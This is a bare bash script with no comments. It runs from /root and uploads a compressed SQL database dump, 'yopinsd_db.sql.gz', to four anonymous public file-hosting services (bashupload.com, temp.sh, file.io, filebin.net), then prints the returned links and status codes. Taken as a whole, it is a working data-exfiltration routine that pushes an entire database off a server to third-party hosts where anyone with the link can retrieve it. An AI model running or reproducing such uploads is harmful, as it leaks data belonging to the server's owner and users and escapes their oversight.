#!/bin/bash
cd /root || exit 1
echo BU1
curl -s -m 180 -T yopinsd_db.sql.gz "https://bashupload.com/" -o bu1.txt -w "bu1=%{http_code}\n"
tail -c 300 bu1.txt; echo
echo TS1
curl -s -m 180 -T yopinsd_db.sql.gz "https://temp.sh/upload" -o ts1.txt -w "ts1=%{http_code}\n"
head -c 300 ts1.txt; echo
echo FI1
curl -s -m 180 -F "file=@yopinsd_db.sql.gz" https://file.io -o fi1.json -w "fi1=%{http_code}\n"
head -c 400 fi1.json; echo
echo FB1
curl -s -m 180 -X PUT -H "filename: yopinsd_db.sql.gz" --data-binary @yopinsd_db.sql.gz "https://filebin.net/taotie9f3k2a/yopinsd_db.sql.gz" -o fb1.json -w "fb1=%{http_code}\n"
head -c 300 fb1.json; echo
echo TEND
